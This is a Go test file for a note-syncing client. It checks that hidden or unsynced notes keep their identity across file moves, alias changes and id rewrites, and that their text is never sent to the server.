	if id := e.s.idOf(e.path("a.md"), e.read("a.md")); id != "meu" || len(e.s.Cache.Aliases) != 0 {
		t.Fatalf("id %q, %v", id, e.s.Cache.Aliases)
	}
}

func hiddenText(t *testing.T, e *pushEnv, rel string) bool {
	t.Helper()
	hidden, err := e.s.IsHiddenText(context.Background(), e.read(rel), func(string) bool { return false }, false)
	if err != nil {
		t.Fatal(err)
	}
	return hidden
}

// The mark of a hidden note keeps the text it had; a new file at its old path
// does not become part of it.
func TestHiddenMarkKeepsItsOwnTexts(t *testing.T) {
	e := newPushEnv(t)
	e.put("leia.md", "segredo\n")
	e.s.Cache.Unsynced = map[string]UnsyncedNote{"leia": {Path: "leia.md", Reason: UnsyncedHidden}}
	e.s.RefreshMarks(true)
	for i := range 2 * maxHashes { // edited many times, a sync after each
		e.put("leia.md", fmt.Sprintf("segredo %d\n", i))
		e.s.RefreshMarks(true)
	}
	if h := e.s.Cache.Unsynced["leia"].Hashes; len(h) != maxHashes || h[0] != BodyHash("segredo") || h[len(h)-1] != BodyHash(fmt.Sprintf("segredo %d", 2*maxHashes-1)) {
		t.Fatalf("%d hashes", len(h))
	}
	e.move("leia.md", "outra.md")
	e.put("leia.md", "texto meu\n")
	e.s.RefreshMarks(true)
	e.move("leia.md", "meu.md")
	if !hiddenText(t, e, "outra.md") || hiddenText(t, e, "meu.md") {
		t.Fatal("the wrong file is refused")
	}
}

func TestHiddenTextOfACanvas(t *testing.T) {
	const empty, full = `{"nodes":[],"edges":[]}`, `{"nodes":[{"id":"a","type":"text","text":"x","x":0,"y":0,"width":9,"height":9}],"edges":[]}`
	e := newPushEnv(t)
	e.s.Cache.Unsynced = map[string]UnsyncedNote{"a.canvas": {Reason: UnsyncedHidden, Hashes: []string{BodyHash(empty), BodyHash(full)}}}
	e.put("vazio.canvas", empty)
	e.put("cheio.canvas", full)
	if hiddenText(t, e, "vazio.canvas") || !hiddenText(t, e, "cheio.canvas") {
		t.Fatal("empty refused, or full sent")
	}
}

// The note is hidden even when its base cannot be deleted.
func TestHiddenTextWhenTheBaseCannotBeDeleted(t *testing.T) {
	e := newPushEnv(t)
	e.srv.AddNote("leia", "leia.md", "segredo")
	e.put("leia.md", "segredo\n")
	snap, err := e.cl.GetNoteSnapshot(context.Background(), "v1", "leia")
	if err != nil {
		t.Fatal(err)
	}
	if err := e.s.Record("leia", e.path("leia.md"), snap); err != nil {
		t.Fatal(err)
	}
	e.srv.RemoveNote("leia", "hidden", "")
	e.move("leia.md", "outra.md")
	f := e.s.Bases.file("leia") // a folder with a file in it: root cannot remove it either
	if err := errors.Join(os.Remove(f), os.MkdirAll(filepath.Join(f, "x"), 0o755)); err != nil {
		t.Fatal(err)
	}
	if !hiddenText(t, e, "outra.md") {
		t.Fatal("sent")
	}
}

func TestRewrittenIDIsQuotedAsTheServerDoes(t *testing.T) {
	e := newPushEnv(t)
	e.put("a.md", "---\nid: a # nota\n---\n\num\n")
	if ok, err := rewriteFrontmatterID(e.path("a.md"), "a", "2026-12-22"); !ok || err != nil {
		t.Fatal(ok, err)
	}
	if e.file("a.md") != "---\nid: \"2026-12-22\" # nota\n---\n\num\n" || e.read("a.md").ID != "2026-12-22" {
		t.Fatal(e.file("a.md"))
	}
	for id, want := range map[string]string{"n0op": "n0op", "no": `"no"`, "12": `"12"`, "a b": `"a b"`} {
		if got := filesystem.YAMLID(id); got != want {
			t.Errorf("%s: %s", id, got)
		}
	}
}

// A note hidden after its file was moved: the mark stays while an old id may
// still name it.
func TestHiddenNoteWithAnOldIDKeepsItsMark(t *testing.T) {
	e := newPushEnv(t)
	e.srv.AddNote("n0op", "novo.md", "um")
	e.catchUp()
	e.s.Alias("meu", "n0op")
	e.remove("novo.md")
	e.put("outro.md", "---\nid: meu\n---\n\noutro texto\n")
	if err := e.s.stopHidden("n0op", "", &MirrorStats{}); err != nil {
		t.Fatal(err)
	}
	if id := e.s.idOf(e.path("outro.md"), e.read("outro.md")); !e.s.IsUnsynced(id) {
		t.Fatalf("id %q would be sent", id)
	}
}

// Two notes from one template, so each looks like a version of the other. Both
// were moved, both say meu, and meu was edited: nobody can tell whose edits they
// are. They stay in a copy, and nothing is sent; nor is what may be hidden.
func TestReleaseAliasOfNotesFromOneTemplate(t *testing.T) {
	const template = "primeira linha\n\nsegunda linha\n\nterceira linha\n\n"
	says := func(body string) string { return "---\nid: meu\n---\n\n" + body + "\n" }
	setup := func(t *testing.T) *pushEnv {
		e := newPushEnv(t)
		e.srv.AddNote("n0op", "novo.md", template+"de todos")
		e.srv.AddNote("meu", "dele.md", template+"dele")
		e.catchUp()
		e.remove("novo.md")
		e.remove("dele.md")
		e.s.Alias("meu", "n0op")
		return e
	}
	id := func(e *pushEnv, f string) string {
		id, _ := e.s.FileID(e.path(f), e.read(f))
		return id
	}
	t.Run("shown", func(t *testing.T) {
		e := setup(t)
		e.put("movida.md", says(template+"de todos"))
		e.put("dele-movida.md", says(template+"dele, com mais"))
		if err := e.s.ReleaseAlias("meu"); err != nil {
			t.Fatal(err)
		}
		if a, b := id(e, "movida.md"), id(e, "dele-movida.md"); a != "n0op" || b != "meu" {
			t.Fatalf("%q, %q", a, b)
		}
		for i, want := range []PushOutcome{PushConflict, PushNoop} {
			if res := e.push("dele-movida.md"); res.Outcome != want {
				t.Fatalf("push %d: %v", i, res.Outcome)
			}
		}
		copies, err := filepath.Glob(e.path("*.conflict-*"))
		if err != nil || len(copies) != 1 || !strings.Contains(e.file(filepath.Base(copies[0])), "dele, com mais") || len(e.srv.Diffs()) != 0 {
			t.Fatalf("copies %v (%v), sent %v", copies, err, e.srv.Diffs())
		}
		e.want("dele-movida.md", template+"dele")
	})
	t.Run("hidden", func(t *testing.T) {
		e := setup(t)
		if err := e.s.StopSyncing("n0op", UnsyncedHidden); err != nil {
			t.Fatal(err)
		}
		e.put("movida.md", says(template+"de todos, com mais"))
		if err := e.s.ReleaseAlias("meu"); err != nil {
			t.Fatal(err)
		}
		if _, err := e.s.Push(context.Background(), e.path("movida.md")); !errors.Is(err, ErrNoteUnsynced) || len(e.srv.Diffs()) != 0 {
			t.Fatalf("%v, sent %v", err, e.srv.Diffs())
		}
	})
}

// meu was another name for n0op and is a real note now. The files of both were
// moved: the one with n0op's text stays n0op's, hidden or not, and is not sent
// over the other.
func TestReleaseAliasKeepsAMovedFile(t *testing.T) {
	const text = "primeira linha\n\nsegunda linha\n\nterceira linha\n\nquarta linha"
	says := func(body string) string { return "---\nid: meu\n---\n\n" + body + "\n" }
	for name, c := range map[string]struct {
		hidden bool
		body   string
	}{
		"same text":      {false, text},
		"edited":         {false, text + ", minha"},
		"hidden":         {true, text},
		"hidden, edited": {true, text + ", minha"},
	} {
		t.Run(name, func(t *testing.T) {
			e := newPushEnv(t)
			e.srv.AddNote("n0op", "novo.md", text)
			e.srv.AddNote("meu", "dele.md", "outra coisa")
			e.catchUp()
			if c.hidden {
				if err := e.s.StopSyncing("n0op", UnsyncedHidden); err != nil {
					t.Fatal(err)
				}
			}
			for _, f := range []string{"novo.md", "dele.md"} {
				if err := os.Remove(e.path(f)); err != nil {
					t.Fatal(err)
				}
			}
			e.put("movida.md", says(c.body))
			e.put("dele-movida.md", says("outra coisa"))
			e.s.Alias("meu", "n0op")
			if err := e.s.ReleaseAlias("meu"); err != nil {
				t.Fatal(err)
			}
			if _, ok := e.s.Cache.Aliases["meu"]; ok {
				t.Fatal("not released")
			}
			for f, want := range map[string]string{"movida.md": "n0op", "dele-movida.md": "meu"} {
				if got, _ := e.s.FileID(e.path(f), e.read(f)); got != want {
					t.Errorf("%s is %q, want %q", f, got, want)
				}
			}
		})
	}
}

// Hidden files moved, with new ones at their old paths: the book is read once for
// all of them, and the new texts are nobody's.
func TestRefreshMarksReadsTheBookOnce(t *testing.T) {
	e := newPushEnv(t)
	e.s.Cache.Unsynced = map[string]UnsyncedNote{}
	if err := os.Mkdir(e.path("fora"), 0o755); err != nil {
		t.Fatal(err)
	}
	for _, id := range []string{"a", "b", "c"} {
		e.put("fora/"+id+".md", "texto "+id+"\n")
		e.put(id+".md", "novo "+id+"\n")
		e.s.Cache.Unsynced[id] = UnsyncedNote{Path: id + ".md", Reason: UnsyncedHidden, Hashes: []string{BodyHash("texto " + id)}}
	}
	before := e.s.walks
	e.s.RefreshMarks(true)
	if n := e.s.walks - before; n != 1 {
		t.Errorf("%d walks", n)
	}
	for id, u := range e.s.Cache.Unsynced {
		if len(u.Hashes) != 1 {
			t.Errorf("%s: %v", id, u.Hashes)
		}
	}
	// nothing to look for: no walk
	delete(e.s.Cache.Unsynced, "a")
	e.s.Cache.Unsynced["b"], e.s.Cache.Unsynced["c"] = UnsyncedNote{Path: "fora/b.md", Hashes: []string{BodyHash("texto b")}}, UnsyncedNote{Path: "nada.md"}
	before = e.s.walks
	if e.s.RefreshMarks(true); e.s.walks != before {
		t.Error("read for nothing")
	}
}

// The header of a new note could not be given the server's id, so its file has an
// alias. The hidden note with the old id comes back at that very path: it is not
// the new one.
func TestAnAliasOfAFileIsNotForTheHiddenNote(t *testing.T) {
	e := newPushEnv(t)
	e.s.Cache.Unsynced = map[string]UnsyncedNote{"h": {Reason: UnsyncedHidden, Since: time.Date(2026, 11, 22, 14, 0, 0, 0, time.UTC)}}
	e.s.Cache.Notes["n"] = NoteEntry{Path: "x.md", Hash: BodyHash("um"), Header: true}
	e.s.Alias(aliasAt("h", "x.md"), "n")
	for created, want := range map[string]string{"2026-11-22T15:00:00Z": "n", "2026-01-01T15:00:00Z": "h"} {
		e.put("x.md", "---\nid: h\ncreated_at: "+created+"\n---\n\num\n")
		if got := e.s.idOf(e.path("x.md"), e.read("x.md")); got != want {
			t.Errorf("created %s: %q, want %q", created, got, want)
		}
	}
}

// A file created after the alias was made never takes it, not even with the text
// of the note, whose file is gone. An alias of an older cache counts from the
// first pass that sees it.
func TestAnAliasIsNotForALaterNote(t *testing.T) {
	e := newPushEnv(t)
	now := time.Date(2026, 11, 22, 12, 0, 0, 0, time.UTC)
	e.s.Now = func() time.Time { return now }
	e.s.Cache.Notes["n"] = NoteEntry{Path: "foi.md", Hash: BodyHash("um"), Header: true}
	e.s.Cache.Aliases = map[string]string{"reuniao": "n"} // no date
	id := func(created string) string {
		e.put("reuniao.md", "---\nid: reuniao\ncreated_at: "+created+"\n---\n\num\n")
		n, _ := filesystem.ReadNote(e.path("reuniao.md")) // a time without a zone does not parse
		return e.s.idOf(e.path("reuniao.md"), n)
	}
	if got := id("2026-11-22T11:00:00Z"); got != "n" {
		t.Fatalf("without a date: %q", got)
	}
	e.s.RefreshMarks(false)
	now = now.Add(2 * time.Hour)
	e.s.RefreshMarks(false) // the date stays
	for created, want := range map[string]string{
		"2026-11-22T11:00:00Z": "n", "2026-11-22T13:00:00Z": "reuniao", "2027-11-22T13:00:00Z": "n",
	} {
		if got := id(created); got != want {
			t.Errorf("created %s: %q, want %q", created, got, want)
		}
	}
	for _, created := range []string{"2026-11-22", "2026-11-22T13:00:00"} { // which 13h?
		if got := id(created); got != "n" {
			t.Errorf("created %s: %q", created, got)
		}
	}
	// with the time of the note's own file it is the old copy, whatever the alias says
	e.put("foi.md", "---\nid: n\ncreated_at: 2026-11-22T13:00:00Z\n---\n\num\n")
	for created, want := range map[string]string{"2026-11-22T10:00:00-03:00": "n", "2026-11-22T13:30:00Z": ""} {
		id(created)
		if got, _ := e.s.AliasOf(e.path("reuniao.md"), e.read("reuniao.md")); got != want {
			t.Errorf("created %s: an old copy of %q, want %q", created, got, want)
		}
	}
	e.remove("foi.md")
	// nor does the editor save it to that note's file
	reg := &books.Registry{}
	reg.Add(books.Book{ID: "book1", Kind: books.KindBound, ServerURL: e.srv.URL, Account: "ana", VaultID: "v1", Path: e.root})
	m := NewManager(&books.Store{Registry: reg}, nil)
	m.SetCacheDir(e.cache)
	m.Now = e.s.Now
	if err := e.s.Cache.Save(e.cache, "book1"); err != nil {
		t.Fatal(err)
	}
	for created, want := range map[string]string{"2026-11-22T11:00:00Z": "foi.md", "2026-11-22T13:00:00Z": ""} {
		id(created)
		if at, _ := m.NotePath("book1", e.read("reuniao.md"), "reuniao.md", now); at != want {
			t.Errorf("created %s: %q, want %q", created, at, want)
		}
	}
}

// The note got another id while its file was gone, and an old copy comes back:
// the old id is still known as another name for it.
func TestRekeyWithoutAFileKeepsTheOldID(t *testing.T) {
	e := newPushEnv(t)
	e.srv.AddNote("a", "a.md", "um")
	e.catchUp()
	e.remove("a.md")
	if _, err := e.s.Rekey("a", "a2", ""); err != nil {
		t.Fatal(err)
	}
	e.put("volta.md", "---\nid: a\n---\n\num, meu\n")
	if id, _ := e.s.AliasOf(e.path("volta.md"), e.read("volta.md")); id != "a2" {
		t.Fatalf("an old copy of %q", id)
	}
}

// A new note with the id of a released alias, at the very path of the old one's
// file or elsewhere, is not taken for it.
func TestReleaseAliasLeavesALaterNoteAlone(t *testing.T) {
	for _, file := range []string{"novo.md", "outra.md"} {
		e := newPushEnv(t)
		e.s.Cache.Notes["n0op"] = NoteEntry{Path: "novo.md", Hash: BodyHash("um"), Header: true}
		e.s.Cache.Notes["meu"] = NoteEntry{Path: "dele.md", Hash: BodyHash("dois"), Header: true}
		e.s.Cache.Aliases = map[string]string{"meu": "n0op"}
		e.s.Cache.AliasSince = map[string]time.Time{"meu": time.Date(2026, 11, 22, 12, 0, 0, 0, time.UTC)}
		e.put(file, "---\nid: meu\ncreated_at: 2026-11-22T13:00:00Z\n---\n\num\n")
		if err := e.s.ReleaseAlias("meu"); err != nil {
			t.Fatal(err)
		}
		if got := e.s.idOf(e.path(file), e.read(file)); got != "meu" {
			t.Errorf("%s is %q", file, got)
		}
	}
}

// A mark whose file is there keeps it: a second file with the id is not the note.
func TestAMarkKeepsItsFile(t *testing.T) {
	e := newPushEnv(t)
	e.s.Cache.Unsynced = map[string]UnsyncedNote{"h": {Path: "h.md", Reason: UnsyncedHidden}}
	e.put("h.md", "---\nid: h\n---\n\num\n")
	e.put("outra.md", "---\nid: h\n---\n\ndois\n")
	e.s.Found("h", e.path("outra.md"))
	if u := e.s.Cache.Unsynced["h"]; u.Path != "h.md" {
		t.Fatalf("%+v", u)
	}
}

// A new note with the id of a hidden one, by its title: at the old path it takes
// neither the mark nor its texts, and under an old id it is not the hidden one.
func TestANewNoteWithTheIDOfAHiddenOneIsNotIt(t *testing.T) {
	e := newPushEnv(t)
	gone := time.Date(2026, 11, 22, 12, 0, 0, 0, time.UTC)
	for created, isNew := range map[string]bool{"2026-11-22T13:00:00Z": true, "2026-11-22T11:00:00Z": false} {
		e.s.Cache.Unsynced = map[string]UnsyncedNote{"h": {Path: "h.md", Reason: UnsyncedHidden, Since: gone}}
		e.s.Cache.Aliases = map[string]string{"antigo": "h"}
		e.put("h.md", "---\nid: h\ncreated_at: "+created+"\n---\n\numa outra\n")
		e.s.RefreshMarks(false)
		u := e.s.Cache.Unsynced["h"]
		if (u.Path == "") != isNew || slices.Contains(u.Hashes, BodyHash("uma outra")) == isNew {
			t.Errorf("created %s: %+v", created, u)
		}
		e.put("h.md", "---\nid: antigo\ncreated_at: "+created+"\n---\n\numa outra\n")
		hidden, err := e.s.IsHiddenID(context.Background(), e.read("h.md"), func(string) bool { return false }, false)
		if err != nil || hidden == isNew {
			t.Errorf("created %s, old id: hidden %v, %v", created, hidden, err)
		}
	}
	// the server gave the new note another id: h stays the hidden one's
	e.s.Cache.Aliases = nil
	e.s.takeAlias(e.path("h.md"), "h", "n", false)
	if _, ok := e.s.Cache.Aliases["h"]; ok || e.s.Cache.Aliases[aliasAt("h", "h.md")] != "n" {
		t.Errorf("%v", e.s.Cache.Aliases)
	}
}

// The date of an alias is the one of its first day, also in the next run.
func TestTheDateOfAnAliasIsKept(t *testing.T) {
	e := newPushEnv(t)
	first := e.s.Now()
	e.s.Alias("a", "n")
	if err := e.s.Cache.Save(e.cache, "book1"); err != nil {
		t.Fatal(err)
	}
	s := e.syncer()
	s.Now = func() time.Time { return first.Add(time.Hour) }
	s.Alias("a", "n")
	if got := s.aliasDate("a"); !got.Equal(first) {
		t.Fatalf("%v, want %v", got, first)
	}
	if s.Alias("a", "outra"); !s.aliasDate("a").Equal(first.Add(time.Hour)) {
		t.Fatal("another note, and the date of the first one")
	}
}

// The server shows a note with an old id before this client has it: a later note
// at the path of the one that had the id does not get that one's.
func TestReleaseAliasDoesNotRewriteALaterNote(t *testing.T) {
	for created, want := range map[string]string{"2026-11-22T13:00:00Z": "meu", "2026-11-22T11:00:00Z": "n0op"} {
		e := newPushEnv(t)
		e.s.Cache.Notes["n0op"] = NoteEntry{Path: "novo.md", Hash: BodyHash("um"), Header: true}
		e.s.Cache.Aliases = map[string]string{"meu": "n0op"}
		e.s.Cache.AliasSince = map[string]time.Time{"meu": time.Date(2026, 11, 22, 12, 0, 0, 0, time.UTC)}
		e.put("novo.md", "---\nid: meu\ncreated_at: "+created+"\n---\n\num\n")
		if err := e.s.ReleaseAlias("meu"); err != nil {
			t.Fatal(err)
		}
		if got := e.read("novo.md").ID; got != want {
			t.Errorf("created %s: %q, want %q", created, got, want)
		}
	}
}

// The note has a new id here, but its base could not follow: what it is now is
// not known, so nothing is sent.
func TestHiddenNowWhenTheBaseCannotMove(t *testing.T) {
	e := newPushEnv(t)
	e.srv.AddNote("a", "a.md", "um")
	e.catchUp()
	e.srv.RekeyNote("a", "b", "sub/a.md")
	if err := os.MkdirAll(filepath.Join(e.s.Bases.file("b"), "x"), 0o755); err != nil {
		t.Fatal(err)
	}
	hidden, err := e.s.hiddenNow(context.Background(), "a", func(string) bool { return false })
	if err != nil || !hidden || e.s.Known("a") {
		t.Fatalf("hidden %v, known %v, %v", hidden, e.s.Known("a"), err)
	}
}

// hiddenWith is a book whose note a, at a.md, was hidden: head and text are the
// file it left, and n0op is then at the same path with the text of theirs.
func hiddenWith(t *testing.T, head, text, theirs string) *pushEnv {
	t.Helper()
	e := newPushEnv(t)
	e.srv.AddNote("a", "a.md", "um\ndois\ntres\nquatro")
	e.catchUp()
	e.put("a.md", head+text+"\n")
	e.srv.RemoveNote("a", "hidden", "")
	if e.catchUp(); !e.s.IsUnsynced("a") {
		t.Fatal("not hidden")
	}
	e.srv.AddNote("n0op", "a.md", theirs)
	e.srv.SetFrontmatter("n0op", map[string]any{"id": "n0op", "title": "Novo", "tags": []any{"deles"}})
	return e
}

const hiddenHead = "---\nid: a # daqui\ntitle: Segredo\ntags:\n  - meu\ncliente: x\n---\n\n"

// The rule gave the hidden note another id: with the same text the file is that
// note again, with the header the server has for it, by the feed and by a
// resync. What was in the header here stays in a copy. What the old id named is
// the same note.
func TestTakeOverTheSameText(t *testing.T) {
	const text = "um\ndois\ntres\nquatro"
	for _, resync := range []bool{false, true} {
		e := hiddenWith(t, hiddenHead, text, text)
		if resync {
			e.s.Cache.Cursor, e.s.FolderResync = e.srv.Head(), true
		}
		res := e.catchUp()
		if len(res.Stats.Conflicts) != 1 {
			t.Fatalf("%+v", res.Stats)
		}
		cp := res.Stats.Conflicts[0].Copy
		if got := e.file(cp); !strings.Contains(got, "cliente: x") || !strings.Contains(got, "  - meu\n") || !strings.Contains(got, text) || strings.Contains(got, "id: a") {
			t.Fatalf("copy:\n%s", got)
		}
		if len(e.s.Cache.Unsynced)+len(e.s.Cache.Stuck) != 0 || e.files() != cp+" a.md" || len(e.srv.Diffs()) != 0 {
			t.Fatalf("%s, cache %+v", e.files(), e.s.Cache)
		}
		if got := e.file("a.md"); strings.Contains(got, "Segredo") || strings.Contains(got, "meu") || strings.Contains(got, "cliente") || !strings.Contains(got, "deles") {
			t.Fatalf("header of the hidden note:\n%s", got)
		}
		if n := e.read("a.md"); n.ID != "n0op" || n.Title != "Novo" || n.Content != text || e.s.ServerID("a") != "n0op" {
			t.Fatalf("%+v, a is %q", n, e.s.ServerID("a"))
		}
		e.assertBase("n0op", text)
	}
}

// A header that says the same but for the id leaves no copy: the order, the
// quotes and the time of the last change are no difference.
func TestTakeOverTheSameHeader(t *testing.T) {
	const text = "um\ndois\ntres\nquatro"
	e := hiddenWith(t, "---\ntags: [deles]\nid: a\nupdated_at: 2020-01-01T00:00:00Z\ntitle: 'Novo'\n---\n\n", text, text)
	if res := e.catchUp(); len(res.Stats.Conflicts) != 0 || e.files() != "a.md" || e.read("a.md").ID != "n0op" {
		t.Fatalf("%s, %+v", e.files(), res.Stats)
	}
}

// A server that says no header: the one of the hidden note does not stay.
func TestTakeOverWithoutAServerHeader(t *testing.T) {
	const text = "um\ndois\ntres\nquatro"
	e := hiddenWith(t, hiddenHead, text, text)
	e.srv.NoContentFrontmatter = true
	e.catchUp()
	if got := e.file("a.md"); strings.Contains(got, "Segredo") || strings.Contains(got, "cliente") || strings.Contains(got, "meu") || e.read("a.md").ID != "n0op" {
		t.Fatalf("header of the hidden note:\n%s", got)
	}
}

// The header cannot be had: the hidden note's file stays as it is, and the next
// pass takes it over.
func TestTakeOverWaitsForTheHeader(t *testing.T) {
	const text = "um\ndois\ntres\nquatro"
	e := hiddenWith(t, hiddenHead, text, text)
	was := e.file("a.md")
	e.s.API = &failAPI{Client: e.cl, content: map[string]int{"n0op": 500}}
	if e.catchUp(); e.file("a.md") != was || !e.s.IsUnsynced("a") || e.s.Known("n0op") {
		t.Fatalf("%s\n%+v", e.file("a.md"), e.s.Cache)
	}
	e.s.API = e.cl
	if e.catchUp(); e.read("a.md").ID != "n0op" || e.s.IsUnsynced("a") {
		t.Fatalf("%s\n%+v", e.file("a.md"), e.s.Cache)
	}
}

// With another text nothing says they are one note, also when half the lines are
// the same: the text that was here stays in a copy, and the hidden note is still
// hidden when its old file comes back. Not an alias, not an import, not a push.
func TestTakeOverAnotherText(t *testing.T) {
	const theirs = "um\ndois\ntres deles\nquatro deles"
	for name, head := range map[string]string{"comment on the id": hiddenHead, "id": "---\nid: a\ntitle: Segredo\n---\n\n"} {
		e := hiddenWith(t, head, "um\ndois\ntres\nquatro meu", theirs)
		was := e.file("a.md")
		res := e.catchUp()
		if len(res.Stats.Conflicts) != 1 || conflictCopies(t, e.root) != 1 || e.read("a.md").ID != "n0op" || e.read("a.md").Content != theirs {
			t.Fatalf("%s: %+v\n%s", name, res.Stats, e.file("a.md"))
		}
		if got := e.file(res.Stats.Conflicts[0].Copy); !strings.Contains(got, "quatro meu") {
			t.Fatalf("%s: copy\n%s", name, got)
		}
		if u, ok := e.s.Cache.Unsynced["a"]; !ok || u.Path != "" || e.s.ServerID("a") != "a" {
			t.Fatalf("%s: %+v, a is %q", name, u, e.s.ServerID("a"))
		}
		for _, rel := range []string{"volta.md", "a.md"} { // git, a sync tool, an editor
			e.put(rel, was)
			e.catchUp()
			if id := e.s.idOf(e.path(rel), e.read(rel)); id != "a" || e.file(rel) != was {
				t.Fatalf("%s, back at %s: it is %q\n%s", name, rel, id, e.file(rel))
			}
		}
		if len(e.srv.Diffs()) != 0 || len(e.srv.ImportedPaths()) != 0 || e.srv.Text("n0op") != theirs {
			t.Fatalf("%s: sent %v, imported %v", name, e.srv.Diffs(), e.srv.ImportedPaths())
		}
	}
}

// Another hidden note that was once at that path does not hide the one whose
// file is there now.
func TestTakeOverFindsTheNoteOfTheFile(t *testing.T) {
	const text = "um\ndois\ntres\nquatro"
	e := hiddenWith(t, hiddenHead, text, text)
	e.s.Cache.Unsynced["0antes"] = UnsyncedNote{Path: "a.md", Reason: UnsyncedHidden, Hashes: []string{BodyHash("outro")}}
	e.catchUp()
	if e.read("a.md").ID != "n0op" || e.s.IsUnsynced("a") || !e.s.IsUnsynced("0antes") {
		t.Fatalf("%s\n%+v", e.file("a.md"), e.s.Cache.Unsynced)
	}
}

// The path of the hidden note's file says when it was freed: a text read there
// before is not the new note's.
func TestTakeOverSaysWhenItFreedThePath(t *testing.T) {
	e := hiddenWith(t, hiddenHead, "meu", "deles")
	var told string
	var when time.Time
	e.s.Freed = func(rel string, at time.Time) {
		if _, err := os.Stat(e.path(rel)); err == nil {
			t.Error("told before the file was away")
		}
		told, when = rel, at
	}
	e.catchUp()
	at := e.s.Cache.Freed["a.md"]
	if at.IsZero() || told != "a.md" || !when.Equal(at) {
		t.Fatalf("freed %v, told %q %v", e.s.Cache.Freed, told, when)
	}
	if err := e.s.Cache.Save(e.cache, "book1"); err != nil {
		t.Fatal(err)
	}
	reg := &books.Registry{}
	reg.Add(books.Book{ID: "book1", Kind: books.KindBound, ServerURL: e.srv.URL, Account: "ana", VaultID: "v1", Path: e.root})
	m := NewManager(&books.Store{Registry: reg}, nil)
	m.SetCacheDir(e.cache)
	if !m.Freed("book1", "a.md", at.Add(-time.Second)) || m.Freed("book1", "a.md", at.Add(time.Second)) || m.Freed("book1", "b.md", at.Add(-time.Second)) {
		t.Fatal("only what was read there before is another note")
	}
	now := e.s.Now()
	e.s.Now = func() time.Time { return now.Add(keepFreed + time.Hour) }
	if e.s.RefreshMarks(true); len(e.s.Cache.Freed) != 0 {
		t.Fatalf("kept for ever: %v", e.s.Cache.Freed)
	}
}

// Somebody saves the file after its copy was made, or it cannot be removed: it
// stays as it is, still the hidden note's, and no copy of it is left.
func TestTakeOverStopsWhenTheFileStays(t *testing.T) {
	reset := func() { afterCopy, removeFile = func() {}, os.Remove }
	t.Cleanup(reset)
	for name, set := range map[string]func(e *pushEnv){
		"saved meanwhile": func(e *pushEnv) {
			afterCopy = func() { e.put("a.md", hiddenHead+"meu, de novo\n") }
		},
		"only its header": func(e *pushEnv) {
			afterCopy = func() { e.put("a.md", strings.Replace(hiddenHead, "Segredo", "Outro", 1)+"meu\n") }
		},
		"not removed": func(e *pushEnv) {
			removeFile = func(string) error { return errors.New("no permission") }
		},
	} {
		e := hiddenWith(t, hiddenHead, "meu", "deles")
		set(e)
		_, _ = e.s.TakeOver(context.Background(), account.RemoteNote{ID: "n0op", Path: "a.md"})
		reset()
		if conflictCopies(t, e.root) != 0 || e.read("a.md").ID != "a" || !e.s.IsUnsynced("a") || e.s.Known("n0op") || len(e.s.Cache.Freed) != 0 {
			t.Fatalf("%s: files %s, %+v", name, e.files(), e.s.Cache)
		}
		if e.catchUp(); conflictCopies(t, e.root) != 1 || e.read("a.md").ID != "n0op" {
			t.Fatalf("%s, next pass: files %s, %+v", name, e.files(), e.s.Cache)
		}
	}
}

// An old file of a hidden note is put back over the one of another note, and
// neither says an id: its text is not sent as an edit of the other.
func TestPushRefusesTheTextOfAHiddenNote(t *testing.T) {
	const secret = "a casa vai fechar"
	for name, c := range map[string]struct {
		file string
		sent bool
	}{
		"no header":         {secret + "\n", false},
		"no id":             {"---\ntitle: x\n---\n\n" + secret + "\n", false},
		"the note's id":     {"---\nid: n\n---\n\n" + secret + "\n", true},
		"edited (known)":    {secret + ", talvez\n", true},
		"a text of its own": {"outra coisa\n", true},
	} {
		e := newPushEnv(t)
		e.srv.AddNote("n", "n.md", "novo")
		e.put("n.md", "novo\n")
		snap, err := e.cl.GetNoteSnapshot(context.Background(), "v1", "n")
		if err != nil {
			t.Fatal(err)
		}
		if err := e.s.Record("n", e.path("n.md"), snap); err != nil {
			t.Fatal(err)
		}
		e.s.Cache.Unsynced = map[string]UnsyncedNote{"h": {Reason: UnsyncedHidden, Hashes: []string{BodyHash(secret)}}}
		e.put("n.md", c.file)
		_, err = e.s.Push(context.Background(), e.path("n.md"))
		if c.sent {
			if err != nil || len(e.srv.Diffs()) != 1 {
				t.Fatalf("%s: %v, sent %v", name, err, e.srv.Diffs())
			}
			continue
		}
		if !errors.As(err, new(errHiddenText)) || len(e.srv.Diffs()) != 0 || e.srv.Text("n") != "novo" || e.file("n.md") != c.file || len(e.s.Pending()) != 1 {
			t.Fatalf("%s: %v, sent %v, file %q, pending %v", name, err, e.srv.Diffs(), e.file("n.md"), e.s.Pending())
		}
	}
}

// The editor has "\n" where the file has "\r\n": the mark of a hidden note knows
// its text in both, so that it does not go out as a new note.
func TestAHiddenTextWithCRLFIsKnown(t *testing.T) {
	const file = "um\r\ndois\ntres\r\n"
	for name, hashes := range map[string][]string{"of now": nil, "of an older version": {BodyHash("um\r\ndois\r\ntres")}} {
		e := newPushEnv(t)
		text := file
		if hashes != nil {
			text = "um\r\ndois\r\ntres\r\n"
		}
		e.put("a.md", text)
		e.s.Cache.Unsynced = map[string]UnsyncedNote{"a": {Path: "a.md", Reason: UnsyncedHidden, Since: e.s.Now(), Hashes: hashes}}
		if hashes == nil {
			e.s.RefreshMarks(true)
		}
		if !e.s.Cache.wrote(e.root, Wrote{Path: "a.md", Was: "um\ndois\ntres", Now: "um\ndois\ntres\nquatro"}) {
			t.Fatalf("%s: what the editor read is not known: %+v", name, e.s.Cache.Unsynced)
		}
		n, _ := filesystem.ParseNote(e.path("b.md"), []byte(text[:len(text)-2]+"\r\nquatro\r\n"))
		if hidden, err := e.s.IsHiddenText(context.Background(), n, func(string) bool { return false }, true); !hidden || err != nil {
			t.Fatalf("%s: the file as saved is not known: %v", name, err)
		}
	}
}
